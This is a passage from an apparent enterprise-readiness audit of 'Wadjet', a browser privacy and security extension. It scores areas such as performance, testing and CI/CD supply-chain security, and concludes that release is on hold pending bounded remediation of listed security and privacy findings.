| **6. Scalability & Performance** | **69** | 5% | **+:** Explicit caps across tabs, warnings, bypasses, forms, resources, cookies, and LRU cache; 30 req/min rate limits; non-backtracking logger regex (`0.25ms`). **−:** 166.8 KB `document_start` content script, 400 `querySelector`/batch `MutationObserver` running even when disabled, 2–3× duplicate scans, wasted aborted scans, 1500ms jsdom perf test hitting ceiling. |
| **7. Maintainability & Code Quality** | **65** | 5% | **+:** Strict TypeScript (`0` errors, `0` `any`), structured error handling, privacy-redacting logger. **−:** Currently failing `npm run lint` (5 errors) and `npm run format:check` (10 files), exact duplicate dead block in `safe-browsing.ts:164-186`, 22 unused exports, `scripts/` unlinted. |
| **8. Testing Quality** | **67** | 8% | **+:** 74/74 substantive Vitest unit/integration/privacy/adversarial tests + 4/4 real Chromium MV3 E2E tests pass. **−:** No coverage tooling or thresholds, zero React UI/hook unit tests, E2E never exercises a live warning interstitial, flaky perf margin, adversarial gaps. |
| **9. CI/CD & Supply-Chain Security** | **58** | 7% | **+:** `0` prod CVEs, `npm ci`, automated post-build MV3 bundle audit. **−:** CI blinds itself to 2 Critical RCE CVEs in `vitest`/`tinypool`, quality gates currently broken, unpinned `@v4` Actions, bundle audit skips `dist/assets/*.js`, no SBOM/provenance/secret-scanning, Firefox/Safari not built in CI. |
| **10. Documentation & Governance** | **78** | 5% | **+:** Comprehensive Threat Model, Privacy Architecture, Security Limitations, API Integrations, Testing Guide, and CWS submission guide. **−:** Specific factual drift (`CHANGELOG.md` CSP, `API_INTEGRATIONS.md` RDAP, undocumented `all_frames: false`/post-load interstitial, stale QA checkboxes). |
| **Weighted Overall Enterprise Readiness** | **69 / 100** | **100%** | **Conditional — Hold Release Pending P0 & P1 Remediation** |

### Bottom-Line Answer

**Can this existing codebase be confidently maintained, extended, distributed, and operated as a trustworthy enterprise-grade privacy and website security extension without compromising its security guarantees?**

**Not as-is today — but yes after focused, bounded remediation (no rewrite required).** Wadjet's underlying engineering and privacy architecture are sound, clean, and verifiable. The defects discovered in this audit — while real and release-blocking (`MED-SEC-001`, `MED-SEC-002`, `MED-PRIV-001`, `MED-SCORE-001`, `MED-CICD-001`) — are **localized, surgical fixes** rather than symptoms of a broken architecture. Completing the **P0** items (estimated 1–2 engineering days) restores CI integrity and eliminates the critical security/privacy bypasses; completing **P1** (estimated 3–5 engineering days) brings scoring honesty, homograph detection, header accuracy, and privacy minimization up to enterprise distribution standards.
